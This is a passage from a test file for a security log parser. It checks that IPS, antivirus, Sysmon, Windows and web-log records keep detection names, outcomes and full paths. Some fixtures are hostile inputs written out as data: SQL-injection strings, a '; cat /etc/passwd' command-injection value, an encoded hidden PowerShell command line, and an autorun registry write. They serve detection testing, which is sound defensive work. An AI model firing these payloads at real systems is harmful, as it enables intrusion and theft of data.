  // property a per-rule detection name never has.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    const offenders: string[] = [];
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string") continue;
        if (/"v1"|=v1\b|"x"/.test(line) || /^gen-/.test(String((c as any)?.label ?? ""))) continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        const a = r?.action;
        if (typeof a !== "string" || !a) continue;
        if (r?.parserUsed === "authlog") continue;
        if (a.trim().split(/\s+/).length < 4 && a.length <= 48) continue;
        offenders.push(`${r?.parserUsed}: ${a.slice(0, 40)}`);
      }
    }
    ok(offenders.length === 0,
      `3dr: no parser files a sentence in the verdict column (${[...new Set(offenders)].slice(0, 6).join(", ")})`);
  }
}

// ── 3ds. What was detected ──────────────────────────────────────────────────
// A detection record's whole content is WHAT was detected: the IPS signature,
// the malware family, the rule that fired. Five parsers dropped that value
// entirely, so the row said something happened and never what, and no rule
// keyed on a family or a signature could match. Found by checking every
// corpus record's detection-name keys against the parser's message and fields.
{
  const fg = parseLogLine(JSON.stringify({
    date: "2024-05-02", time: "14:22:11", tz: "+0000", eventtime: 1714659731443210123,
    logid: "0419016384", type: "utm", subtype: "ips", level: "alert", devname: "FG100F-EDGE",
    srcip: "203.0.113.77", dstip: "10.4.0.21", dstport: 443, action: "dropped",
    attack: "SQL.Injection", policyid: 12, severity: "critical" }));
  ok(/attack=SQL\.Injection/.test(String(fg?.message)),
    `3ds: an IPS record names what it dropped the connection FOR (got ${JSON.stringify(fg?.message)})`);
  ok(fg?.level === "error",
    `3ds: …and a device-stated critical is not filed as warn by a verb list (got ${fg?.level})`);
  // `proto ?? 0` then String(0) fed safeProto IP protocol number 0 — HOPOPT.
  ok(fg?.protocol === undefined,
    `3ds: a record with no proto asserts no transport (got ${JSON.stringify(fg?.protocol)})`);
  const fgProto = parseLogLine(JSON.stringify({
    logid: "0000000013", type: "traffic", subtype: "forward", devname: "FG100F-EDGE",
    srcip: "10.1.1.5", dstip: "10.2.2.6", dstport: 443, proto: 6, action: "accept" }));
  ok(fgProto?.protocol === "tcp",
    `3ds: …and a record that states one still gets it (got ${JSON.stringify(fgProto?.protocol)})`);

  const amp = parseLogLine(JSON.stringify({
    date: "2026-08-08T14:22:31+00:00", event_type: "Threat Quarantined",
    computer: { hostname: "FIN-WS-2214.corp.example", ip_addresses: ["10.44.2.117"] },
    threat_name: "W32.Ransom.Conti", file: { file_name: "invoice_scan.exe" } }));
  ok(/W32\.Ransom\.Conti/.test(String(amp?.message)),
    `3ds: the malware FAMILY survives alongside the file (got ${JSON.stringify(amp?.message)})`);
  ok(/invoice_scan\.exe/.test(String(amp?.message)),
    `3ds: …and the file alongside the family (got ${JSON.stringify(amp?.message)})`);

  const s1fw = parseLogLine(JSON.stringify({
    eventType: "firewallControl", agentComputerName: "S1-EP-40", agentIpV4: "10.12.13.14",
    ruleName: "Block outbound RDP", sourceIp: "10.12.13.14", destinationIp: "45.83.64.9",
    destinationPort: 3389, action: "blocked", protocol: "TCP" }));
  ok(/Block outbound RDP/.test(String(s1fw?.message)),
    `3ds: a firewall-control event names its rule (got ${JSON.stringify(s1fw?.message)})`);
  ok(!/^threat\b/.test(String(s1fw?.message)),
    `3ds: …and a blocked connection is not labelled a threat detection (got ${JSON.stringify(s1fw?.message)})`);
  // A real threat export must keep its own composition.
  const s1thr = parseLogLine(JSON.stringify({
    threatInfo: { threatName: "mimikatz.exe", classification: "Malware",
                  mitigationStatus: "not_mitigated", filePath: "C:\\Users\\a\\mimikatz.exe" },
    agentRealtimeInfo: { agentComputerName: "S1-EP-12", agentIpV4: "10.12.13.15" } }));
  ok(/mimikatz\.exe/.test(String(s1thr?.message)) && /not_mitigated/.test(String(s1thr?.message)),
    `3ds: …while a threat export is unchanged (got ${JSON.stringify(s1thr?.message)})`);

  // Mimecast's SIEM feed capitalises the keys the policy-log path reads.
  const mc = parseLogLine(JSON.stringify({
    datetime: "2026-07-02T14:20:05+0000", aCode: "aBcD1234EfGh5678", acc: "C1A2B3",
    IP: "192.0.2.55", Dir: "Inbound", MsgId: "<CADn+abc123@mail.example.com>",
    Subject: "Invoice #4471 past due", headerFrom: "billing@vendor.example",
    Sender: "billing@vendor.example", Rcpt: "ap@example.com", Act: "Rej",
    Spam: "true", SpamScore: "9.4", Virus: "false", TlsVersion: "TLSv1.3" }));
  ok(/Invoice #4471 past due/.test(String(mc?.message)),
    `3ds: a rejected mail names its subject (got ${JSON.stringify(mc?.message)})`);
  ok(mc?.user === "billing@vendor.example" && (mc as any)?.fields?.targetUser === "ap@example.com",
    `3ds: …and both ends of it (got user=${mc?.user} to=${JSON.stringify((mc as any)?.fields?.targetUser)})`);
  ok(!/subj: ""/.test(String(mc?.message)),
    `3ds: …with no empty subject asserted (got ${JSON.stringify(mc?.message)})`);

  const nsk = parseLogLine(JSON.stringify({
    _id: "a1b2c3d4e5f6", timestamp: 1751465000, type: "nspolicy", alert: "yes",
    alert_name: "DLP-CreditCard", alert_type: "DLP", action: "block", app: "Google Drive",
    user: "jsmith@example.com", srcip: "10.1.2.3", dstip: "142.250.80.14",
    url: "drive.google.com/uc?id=abc", policy: "Block-CreditCard-Upload", severity: "high" }));
  ok(/DLP-CreditCard/.test(String(nsk?.message)),
    `3ds: a Netskope alert carries its own name, not only the policy (got ${JSON.stringify(nsk?.message)})`);
}

// ── 3dt. Two canonical columns holding something else ───────────────────────
// `fields.outcome` answers one question — did this succeed or fail — and
// `source` names the PRODUCT. Both had other things filed in them, and in both
// cases the effect is the same: the column stops being groupable, so the
// cross-vendor query it exists for silently returns the wrong set.
{
  // Measured across the corpus, `outcome` held FOURTEEN distinct values. 197
  // records used success/failure; the rest filed a LIFECYCLE STATE ("open",
  // "New", "ACTIVE", "atRisk", "FINISHED") or a REMEDIATION VERB ("Quarantine",
  // "Remove"). A finding that is open has no outcome yet — that is what open
  // means — so `outcome=failure` silently skipped every unresolved finding.
  // A record that actually reaches a parser — no `if (fields)` guard, which
  // would let this pass vacuously the moment the record stopped being claimed.
  const gscc: any = parseLogLine(JSON.stringify({
    finding: { name: "organizations/1/sources/2/findings/3", state: "ACTIVE",
               category: "PUBLIC_BUCKET_ACL", severity: "HIGH",
               resourceName: "//storage.googleapis.com/prod-bucket",
               eventTime: "2026-08-01T00:00:00Z" },
    notificationConfigName: "organizations/1/notificationConfigs/scc" }));
  ok(gscc?.parserUsed === "gcp-scc-json",
    `3dt: the SCC record reaches its parser (got ${gscc?.parserUsed})`);
  ok(gscc?.fields?.outcome === undefined,
    `3dt: a lifecycle state is not an outcome (got ${JSON.stringify(gscc?.fields?.outcome)})`);
  ok(String(gscc?.fields?.findingState ?? "") === "ACTIVE",
    `3dt: …it is a finding state (got ${JSON.stringify(gscc?.fields?.findingState)})`);
  // The routing is done at the one place every parser's fields pass through, so
  // exercise the helper directly too — a parser that files one tomorrow is
  // covered without a new assertion.
  ok(normalizeOutcomeFields({ outcome: "atRisk" })?.findingState === "atRisk"
     && normalizeOutcomeFields({ outcome: "atRisk" })?.outcome === undefined,
    `3dt: a risk state routes to findingState`);
  ok(normalizeOutcomeFields({ outcome: "Quarantine" })?.remediationAction === "Quarantine"
     && normalizeOutcomeFields({ outcome: "Quarantine" })?.outcome === undefined,
    `3dt: a remediation verb routes to remediationAction`);
  ok(normalizeOutcomeFields({ outcome: "failure" })?.outcome === "failure"
     && normalizeOutcomeFields({ outcome: "success" })?.outcome === "success",
    `3dt: …and a real outcome is untouched`);
  // `blocked` used to stay put here, on the reasoning that whether a blocked
  // request is a success (the control worked) or a failure (the request did not
  // complete) depends on whose outcome is asked about, and the record does not
  // say. That reasoning is right and it is the reason the value does not belong
  // in this column AT ALL: where the record does not resolve the question, the
  // column has no answer, and an empty field says so honestly — which is the
  // conclusion `_deriveOutcome` already reached for the same case, refusing to
  // derive any outcome from a firewall deny. The verdict is not lost; it is in
  // the action column, where EXNORM puts it. See
  // tests/a-typed-column-holds-a-value-of-its-type.test.ts section 10, which
  // checks the vocabulary over the whole corpus and that a blocked record keeps
  // its action.
  ok(normalizeOutcomeFields({ outcome: "blocked" })?.outcome === undefined,
    `3dt: …and a verdict the record does not resolve either way is not an outcome`);
  // A key the parser set itself is never overwritten.
  ok(normalizeOutcomeFields({ outcome: "open", findingState: "REOPENED" })?.findingState === "REOPENED",
    `3dt: …and a state the parser already stated wins`);

  // `source` is the PRODUCT column — 22 shipped rules read it ("source contains
  // amazonaws.com", "source regex (GitHub|GitLab|Bitbucket)"). Thirty-five
  // sites preferred the MACHINE NAME over it, each written as
  // `source: computer ?? "windows"` — the fallback already saying what belongs
  // there. Every endpoint became its own source, so the column stopped
  // identifying the product and no source-keyed rule could match.
  const sysJson = parseLogLine(JSON.stringify({
    EventID: 1, Channel: "Microsoft-Windows-Sysmon/Operational", Computer: "FIN-WS-2214",
    Image: "C:\\Users\\amcguire\\Downloads\\invoice_scan.exe", CommandLine: "invoice_scan.exe -q",
    ParentImage: "C:\\Windows\\explorer.exe", User: "CORP\\amcguire",
    UtcTime: "2026-08-08 14:22:31.123" }));
  ok(sysJson?.source !== "FIN-WS-2214",
    `3dt: a Sysmon JSON record's source is the product, not the machine (got ${JSON.stringify(sysJson?.source)})`);
  ok(sysJson?.hostname === "FIN-WS-2214",
    `3dt: …and the machine is still the hostname (got ${JSON.stringify(sysJson?.hostname)})`);
  // Its text sibling always got this right; the two must now agree.
  const sysText = parseLogLine(
    "<13>Aug  9 14:22:31 WKS-01 Microsoft-Windows-Sysmon[1234]: Event ID: 1 "
    + 'Image: C:\\Windows\\System32\\cmd.exe CommandLine: "cmd /c whoami" User: CORP\\amcguire '
    + "ProcessGuid: {aaa} ParentImage: C:\\Windows\\explorer.exe");
  ok(String(sysJson?.source ?? "").includes("sysmon") && String(sysText?.source ?? "").includes("sysmon"),
    `3dt: …and both Sysmon shapes name the same product ` +
    `(json=${JSON.stringify(sysJson?.source)} text=${JSON.stringify(sysText?.source)})`);

  // The class. `authlog` and `gelf` are the adjudicated exceptions: both carry
  // a SYSLOG/GELF transport host in `source`, there is no `?? "<product>"`
  // fallback stating otherwise, and naming the sending host is a defensible
  // reading for a transport rather than a product. They are named here so the
  // exception is a decision on the record and not a hole.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    // barracuda-waf is the third: the appliance's syslog host name IS the
    // product name, so source and hostname coincide legitimately.
    const ADJUDICATED = new Set(["authlog", "gelf", "barracuda-waf"]);
    const offenders = new Set<string>();
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string") continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        const s = String(r?.source ?? ""), h = String(r?.hostname ?? "");
        if (!s || !h || s !== h) continue;
        if (ADJUDICATED.has(String(r?.parserUsed))) continue;
        offenders.add(`${r?.parserUsed}: ${s}`);
      }
    }
    ok(offenders.size === 0,
      `3dt: no parser files the machine name as the product (${[...offenders].slice(0, 6).join(", ")})`);
  }

  // The outcome class itself. Measured at 14 distinct values before this fix;
  // the vocabulary below is what survives, and anything else is a lifecycle
  // state or a verb that belongs in another key. This is the assertion that
  // keeps all nine parsers fixed and catches the tenth.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    const OK = /^(?:success|failure|failed|error|blocked)$/i;
    const bad = new Set<string>();
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string") continue;
        // Guard-probe fixtures fill every string field with "v1"/"X1", which
        // produces values like "okx1" that describe nothing real.
        if (/"v1"|=v1\b|X1"/.test(line) || /^gen-/.test(String((c as any)?.label ?? ""))) continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        const o = r?.fields?.outcome;
        if (typeof o !== "string" || !o) continue;
        if (OK.test(o)) continue;
        bad.add(`${r?.parserUsed}: ${o}`);
      }
    }
    ok(bad.size === 0,
      `3dt: fields.outcome holds only an outcome (${[...bad].slice(0, 8).join(", ")})`);
  }

  // Thirty-five sites shared the shape `source: <host> ?? "<product>"`, and only
  // sixteen of the parsers holding them are reached by a corpus record — so the
  // behavioural check above cannot see the other nineteen, and reverting the
  // file that holds them left this gate green. Read the source instead: the
  // pattern itself is the defect, because the fallback literal is by
  // construction the product name and the left operand is by construction not.
  {
    const dir = path.join(process.cwd(), "server/parsers");
    const PAT = /^\s*source: [A-Za-z_][A-Za-z0-9_.]* (?:\?\?|\|\|) "[^"]+",\s*$/;
    const hits: string[] = [];
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".ts")) continue;
      const src = fs.readFileSync(path.join(dir, f), "utf8").split("\n");
      src.forEach((l, i) => { if (PAT.test(l)) hits.push(`${f}:${i + 1} ${l.trim()}`); });
    }
    // CloudTrail's `obj.eventSource` ("s3.amazonaws.com") and GCP's
    // `payload.serviceName` ARE product identifiers — they are what the shipped
    // `source contains "amazonaws.com"` rules match on — so the left operand
    // naming a service, not a machine, is the whole distinction. Those use
    // `||` with a service field and are listed here by name rather than by a
    // pattern that cannot tell them apart.
    const OK = /obj\.eventSource|payload\.serviceName|obj\.product|obj\.source|\bsrc\b/;
    const bad2 = hits.filter(h => !OK.test(h));
    ok(bad2.length === 0,
      `3dt: no parser prefers a machine name over its product name (${bad2.slice(0, 4).join(" | ")})`);
    ok(hits.length >= 4,
      `3dt: the source scan actually ran (${hits.length} \`source: x ?? "y"\` sites seen)`);
  }
}

// ── 3du. Two more Sysmon events whose subject was not the actor ─────────────
// The earlier pass through this parser established the argument — "the object
// acted upon is the detection, and only the actor was kept" — and fixed the
// registry, DNS, pipe and file-create events. Two were missed, and both are
// events where the actor is a signed Microsoft binary doing nothing unusual.
{
  const sx = (eid: string, data: string) =>
    parseLogLine("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
      + `<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>${eid}</EventID>`
      + "<Computer>WKS-SYSMON-15</Computer></System><EventData>" + data + "</EventData></Event>");

  // EventID 7 (ImageLoad). The loaded MODULE is the subject: an unsigned
  // C:\Users\Public\evil.dll inside lsass.exe rendered, in full, as
  // "C:\Windows\System32\lsass.exe".
  const load = sx("7",
    "<Data Name='UtcTime'>2026-06-30 14:45:00.100</Data>"
    + "<Data Name='Image'>C:\\Windows\\System32\\lsass.exe</Data>"
    + "<Data Name='ImageLoaded'>C:\\Users\\Public\\evil.dll</Data>"
    + "<Data Name='Signed'>false</Data>"
    + "<Data Name='Hashes'>SHA256=c1d2e3f4a5b60718293a4b5c6d7e8f90c1d2e3f4a5b60718293a4b5c6d7e8f90</Data>");
  ok(/evil\.dll/.test(String(load?.message)),
    `3du: an image load names the module that was loaded (got ${JSON.stringify(load?.message)})`);
  ok(/signed=false/.test(String(load?.message)),
    `3du: …and that it was unsigned (got ${JSON.stringify(load?.message)})`);
  ok((load as any)?.fields?.targetObject === "C:\\Users\\Public\\evil.dll",
    `3du: …as a column too (got ${JSON.stringify((load as any)?.fields?.targetObject)})`);
  ok(load?.level === "warn",
    `3du: an unsigned module inside a process is not level info (got ${load?.level})`);
  // …and the ordinary case stays ordinary, or the level says nothing.
  const signedLoad = sx("7",
    "<Data Name='Image'>C:\\Windows\\System32\\lsass.exe</Data>"
    + "<Data Name='ImageLoaded'>C:\\Windows\\System32\\amsi.dll</Data>"
    + "<Data Name='Signed'>true</Data>");
  ok(signedLoad?.level === "info",
    `3du: …while a signed module load stays info (got ${signedLoad?.level})`);

  // EventID 3 (NetworkConnect). The PEER is the subject, and it reached the
  // typed columns but never the message — which 1412 of the 1440 shipped rule
  // conditions read.
  const net = sx("3",
    "<Data Name='Image'>C:\\Users\\Public\\svchost.exe</Data>"
    + "<Data Name='DestinationIp'>203.0.113.45</Data>"
    + "<Data Name='DestinationPort'>443</Data>"
    + "<Data Name='Protocol'>tcp</Data><Data Name='Initiated'>true</Data>");
  ok(/203\.0\.113\.45:443/.test(String(net?.message)),
    `3du: a network connection names where it went (got ${JSON.stringify(net?.message)})`);
  ok(net?.protocol === "tcp",
    `3du: …and the transport reaches its column (got ${JSON.stringify(net?.protocol)})`);
  ok(net?.destinationIp === "203.0.113.45" && net?.sourceIp === undefined,
    `3du: …with the peer as the destination and no invented source ` +
    `(got src=${net?.sourceIp} dst=${net?.destinationIp})`);

  // A registry write to an autorun location is persistence; one anywhere else
  // in the hive usually is not, and the level must still tell them apart.
  const runKey = sx("13",
    "<Data Name='Image'>C:\\Windows\\System32\\reg.exe</Data>"
    + "<Data Name='TargetObject'>HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater</Data>"
    + "<Data Name='Details'>C:\\ProgramData\\updater.exe</Data>");
  ok(runKey?.level === "warn",
    `3du: a write to an autorun key is not level info (got ${runKey?.level})`);
  const plainKey = sx("13",
    "<Data Name='Image'>C:\\a.exe</Data>"
    + "<Data Name='TargetObject'>HKLM\\SOFTWARE\\Acme\\Settings\\Theme</Data>"
    + "<Data Name='Details'>dark</Data>");
  ok(plainKey?.level === "info",
    `3du: …while an ordinary registry write stays info (got ${plainKey?.level})`);
  // The JSON sibling of this parser graded both of these correctly all along —
  // same product, same event, two shapes. Pin that they now agree.
  const jsonLoad = parseLogLine(JSON.stringify({
    EventID: 13, Channel: "Microsoft-Windows-Sysmon/Operational", Computer: "WKS-SYSMON-15",
    Image: "C:\\Windows\\System32\\reg.exe",
    TargetObject: "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
    Details: "C:\\ProgramData\\updater.exe", UtcTime: "2026-06-30 14:45:00.100" }));
  ok(jsonLoad?.level === runKey?.level,
    `3du: the two Sysmon shapes grade the same event alike ` +
    `(json=${jsonLoad?.level} xml=${runKey?.level})`);
}

// ── 3dv. A path cut at its first space ──────────────────────────────────────
// The shared extractor's process/parent value pattern excluded whitespace, so
// every Windows path containing one stopped there:
// `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE` was stored as
// `C:\Program`. That is a FABRICATED value, not a short one — no such path
// exists, it groups every Program Files binary in the estate into one bucket,
// and a query for the real path matches nothing. _kvMatch already solves this
// (a quoted value runs to its closing quote, a bare one is cut at the next
// ` key=` pair, "because Windows paths legitimately contain spaces" in its own
// words) — a value pattern that never captures the space defeated it.
{
  const p4688 = parseLogLine(JSON.stringify({
    EventTime: "2026-08-06 13:05:41", Hostname: "WKSTN-4471.corp.example.com", EventID: 4688,
    SourceName: "Microsoft-Windows-Security-Auditing", Channel: "Security",
    Category: "Process Creation", SubjectUserName: "a.okafor", SubjectDomainName: "CORP",
    NewProcessId: "0x1a44",
    NewProcessName: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    ParentProcessName: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    CommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgA" }));
  ok((p4688 as any)?.fields?.parentProcess === "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    `3dv: a path with a space survives whole (got ${JSON.stringify((p4688 as any)?.fields?.parentProcess)})`);
  // …asserted against the shared extractor directly, not only through a parser.
  // A parser that sets the key itself WINS the merge, so routing this only
  // through parseWindowsProcessCreateJson would mask the helper the moment that
  // parser populated it — which is exactly what happened while writing this.
  {
    const ex = _extractDetectionFields(JSON.stringify({
      NewProcessName: "C:\\Program Files\\Acme Corp\\bin\\svc.exe",
      ParentProcessName: "C:\\Program Files (x86)\\Vendor\\host.exe" }), "") ?? {};
    ok(ex.processName === "C:\\Program Files\\Acme Corp\\bin\\svc.exe",
      `3dv: the extractor itself keeps the whole path (got ${JSON.stringify(ex.processName)})`);
    ok(ex.parentProcess === "C:\\Program Files (x86)\\Vendor\\host.exe",
      `3dv: …and the whole parent path (got ${JSON.stringify(ex.parentProcess)})`);
  }
  // …and the widened pattern must not weld the NEXT field onto the path.
  const bareKv = parseLogLine(
    "Aug  9 14:22:31 web01 edr: Image=C:\\Program Files\\Acme\\svc.exe User=CORP\\amcguire action=blocked");
  ok(!/\s+[A-Za-z_][\w.-]{1,30}\s*=/.test(String((bareKv as any)?.fields?.processName ?? "")),
    `3dv: …and an unquoted value still stops at the next key ` +
    `(got ${JSON.stringify((bareKv as any)?.fields?.processName)})`);

  // The message carried BASENAMES only, so a masquerading powershell.exe in a
  // world-writable directory rendered byte-for-byte like the real one — and the
  // message is what the rules read.
  const masq = parseLogLine(JSON.stringify({
    EventTime: "2026-08-06 13:05:41", Hostname: "WKSTN-4471", EventID: 4688,
    SourceName: "Microsoft-Windows-Security-Auditing", Channel: "Security",
    SubjectUserName: "a.okafor", SubjectDomainName: "CORP",
    NewProcessName: "C:\\Users\\Public\\powershell.exe",
    ParentProcessName: "C:\\Windows\\explorer.exe", CommandLine: "powershell.exe -enc AAA" }));
  ok(/C:\\Users\\Public\\powershell\.exe/.test(String(masq?.message)),
    `3dv: a 4688 message names the image, not only the basename (got ${JSON.stringify(masq?.message)})`);
  ok(String(masq?.message) !== String(p4688?.message),
    `3dv: …so a masquerading binary is distinguishable from the real one`);
  const noParent = parseLogLine(JSON.stringify({
    EventID: 4688, SourceName: "Microsoft-Windows-Security-Auditing", Channel: "Security",
    NewProcessName: "C:\\Windows\\System32\\cmd.exe" }));
  ok(!/parent=\?|user=\?/.test(String(noParent?.message)),
    `3dv: …and a record with no parent or user states neither (got ${JSON.stringify(noParent?.message)})`);

  // The Sysmon JSON DNS event named the browser and not the domain: `image` won
  // the `??` chain ahead of QueryName. Its XML sibling extracted QueryName all
  // along — the same shape asymmetry as EventID 7 and 3 last round.
  const dns = parseLogLine(JSON.stringify({
    EventID: 22, Provider: "Microsoft-Windows-Sysmon", Computer: "WKS-SYSMON-09",
    UtcTime: "2026-06-30 13:20:00.000", ProcessId: "8899",
    Image: "C:\\Program Files\\Google\\Chrome\\chrome.exe",
    QueryName: "c2.evil-domain.example", QueryStatus: "0",
    QueryResults: "91.240.118.168;", User: "CORP\\dwhite" }));
  ok(/c2\.evil-domain\.example/.test(String(dns?.message)),
    `3dv: a DNS query names the domain queried (got ${JSON.stringify(dns?.message)})`);
  ok(/91\.240\.118\.168/.test(String(dns?.message)),
    `3dv: …and what it resolved to, which joins it to a connection (got ${JSON.stringify(dns?.message)})`);
  ok((dns as any)?.fields?.processName === "C:\\Program Files\\Google\\Chrome\\chrome.exe",
    `3dv: …with the querying process whole (got ${JSON.stringify((dns as any)?.fields?.processName)})`);

  // Two AV detections named the family and the host and not the file.
  const bd = parseLogLine(JSON.stringify({
    module: "antimalware", computer_name: "GZ-EP-27", computer_ip: "10.55.6.9", user: "osmith",
    malware_name: "Gen:Variant.Ursu.774411", malware_type: "file",
    file_path: "C:\\Users\\osmith\\Downloads\\payload.scr", final_status: "blocked",
    detection_type: "on-access", threat_type: "trojan" }));
  ok(String(bd?.message).includes("path=C:\\Users\\osmith\\Downloads\\payload.scr"),
    `3dv: an AV detection names what it quarantined (got ${JSON.stringify(bd?.message)})`);
  const amp = parseLogLine(JSON.stringify({
    date: "2026-08-08T14:22:31+00:00", event_type: "Threat Detected",
    computer: { hostname: "FIN-WS-2214.corp.example", ip_addresses: ["10.44.2.117"] },
    threat_name: "W32.7F83B1657F-95.SBX.TG",
    file: { file_name: "invoice_scan.exe", file_path: "C:\\Users\\amcguire\\Downloads\\invoice_scan.exe" } }));
  ok(/Downloads/.test(String(amp?.message)),
    `3dv: …and where it was, not only its basename (got ${JSON.stringify(amp?.message)})`);

  // The class: no canonical path field may end at a directory that does not
  // exist. `C:\Program` is the signature of the cut this fixes.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    const CUT = /^[A-Za-z]:\\(?:Program|Documents|Users\\All)$/i;
    const bad = new Set<string>();
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string") continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        for (const k of ["processName", "parentProcess", "filePath"]) {
          const v = r?.fields?.[k];
          if (typeof v === "string" && CUT.test(v)) bad.add(`${r?.parserUsed}.${k}=${v}`);
        }
      }
    }
    ok(bad.size === 0,
      `3dv: no path field ends at a cut directory (${[...bad].slice(0, 6).join(", ")})`);
  }
}

// ── 3dw. The rest of the same cut ───────────────────────────────────────────
// 3dv fixed the process/parent value patterns. Auditing every _kvMatch caller
// afterwards found three more passing the same whitespace-excluding pattern,
// and the URL one is the worst of the four: an injection payload is mostly
// spaces, so the canonical URL column was cut at exactly the character where
// the attack begins. Percent-encoded payloads were unaffected, which is what
// hid it — the encoded form of the same attack stored fine.
{
  const ex = (o: any) => _extractDetectionFields(JSON.stringify(o), "") ?? {};

  ok(ex({ url: "/search?q=1' OR '1'='1" }).requestUrl === "/search?q=1' OR '1'='1",
    `3dw: a query string keeps the half that made it interesting ` +
    `(got ${JSON.stringify(ex({ url: "/search?q=1' OR '1'='1" }).requestUrl)})`);
  ok(ex({ request_url: "/item?id=1 UNION SELECT password FROM users" }).requestUrl
      === "/item?id=1 UNION SELECT password FROM users",
    `3dw: …including a UNION SELECT (got ${JSON.stringify(ex({ request_url: "/item?id=1 UNION SELECT password FROM users" }).requestUrl)})`);
  ok(ex({ url: "https://acme.example/a?b=c d" }).requestUrl === "https://acme.example/a?b=c d",
    `3dw: …on the absolute form too (got ${JSON.stringify(ex({ url: "https://acme.example/a?b=c d" }).requestUrl)})`);
  // IIS names the query string separately, and it was not in the key list at
  // all — so on a W3C log the half that carries the payload was never read.
  ok(String(ex({ "cs-uri-query": "/ping?host=127.0.0.1; cat /etc/passwd" }).requestUrl ?? "")
      .includes("/etc/passwd"),
    `3dw: the IIS query-string field is read (got ${JSON.stringify(ex({ "cs-uri-query": "/ping?host=127.0.0.1; cat /etc/passwd" }).requestUrl)})`);
  // …and the widening must not weld a request line's protocol version on, nor
  // run past the next key in an unquoted record.
  const bareHttp = _extractDetectionFields(
    "src=10.1.1.5 url=/a?b=1 OR 2=2 HTTP/1.1 status=200 method=GET", "") ?? {};
  ok(bareHttp.requestUrl === "/a?b=1 OR 2=2",
    `3dw: a bare request line stops before the HTTP version (got ${JSON.stringify(bareHttp.requestUrl)})`);
  const bareNext = _extractDetectionFields("src=10.1.1.5 url=/search?q=1 UNION SELECT x status=403", "") ?? {};
  ok(bareNext.requestUrl === "/search?q=1 UNION SELECT x",
    `3dw: …and before the next key (got ${JSON.stringify(bareNext.requestUrl)})`);

  // A file name with a space is the ordinary case, not an exotic one, and
  // fileName is the DLP and exfiltration pivot.
  ok(ex({ FileName: "Q3 Financial Report.xlsx" }).fileName === "Q3 Financial Report.xlsx",
    `3dw: a file name keeps its spaces (got ${JSON.stringify(ex({ FileName: "Q3 Financial Report.xlsx" }).fileName)})`);
  const bareFn = _extractDetectionFields("act=quarantine FileName=Q3 Report.xlsx sha256=abc user=bob", "") ?? {};
  ok(bareFn.fileName === "Q3 Report.xlsx",
    `3dw: …and an unquoted one still stops at the next key (got ${JSON.stringify(bareFn.fileName)})`);

  // The same cut on a principal. "John" identifies nobody and collides across
  // every John in the directory — worse than empty, because it gets counted.
  ok(ex({ TargetUserName: "John Smith", EventID: 4720 }).targetUser === "John Smith",
    `3dw: a display-name principal is not cut to a first name ` +
    `(got ${JSON.stringify(ex({ TargetUserName: "John Smith", EventID: 4720 }).targetUser)})`);
  ok(ex({ TargetUserName: "jsmith", EventID: 4720 }).targetUser === "jsmith",
    `3dw: …and an ordinary sAMAccountName is unchanged`);

  // The corpus demonstrates it: a Zeek HTTP record carrying a real SQLi probe.
  const zeek = parseLogLine(JSON.stringify({
    ts: 1751465000.5, uid: "CxT1", "id.orig_h": "203.0.113.5", "id.resp_h": "10.0.0.7",
    "id.orig_p": 51222, "id.resp_p": 80, method: "GET", host: "shop.acme.example",
    uri: "/login.php?id=1' OR '1'='1", status_code: 200, _path: "http" }));
  ok(String((zeek as any)?.fields?.requestUrl ?? "").includes("OR '1'='1"),
    `3dw: the corpus record's payload survives (got ${JSON.stringify((zeek as any)?.fields?.requestUrl)})`);
}

// ── 3dx. The same cut, in the text parsers' own copies ──────────────────────
// 3dv and 3dw fixed the SHARED extractor. Sixty-two extraction sites across the
// text parsers had their own copy of the pattern —
// `line.match(/\bpolicy=([^\s,]+)/)` — which is correct for a bare value and
// wrong for every quoted one. A vendor quotes precisely when the value has a
// space, so it failed exactly on the records that needed it, and it failed in
// the worst way: the capture kept the OPENING QUOTE and stopped inside the
// string, giving `"Internet_Access`. Not a shortened value — a different one,
// matching no policy that exists, and rendering as an unterminated quote.
//
// Found by MUTATION rather than by reading the corpus: the corpus simply had no
// quoted example for most of these parsers, so a sweep over it proved nothing.
// Each text record's unquoted `key=value` was re-emitted as `key="value with a
// space"` — the same fact, spelled the way the vendor spells it when the value
// needs quoting — and the full value must still survive.
{
  // The helper itself, so a parser migrated tomorrow inherits the contract.
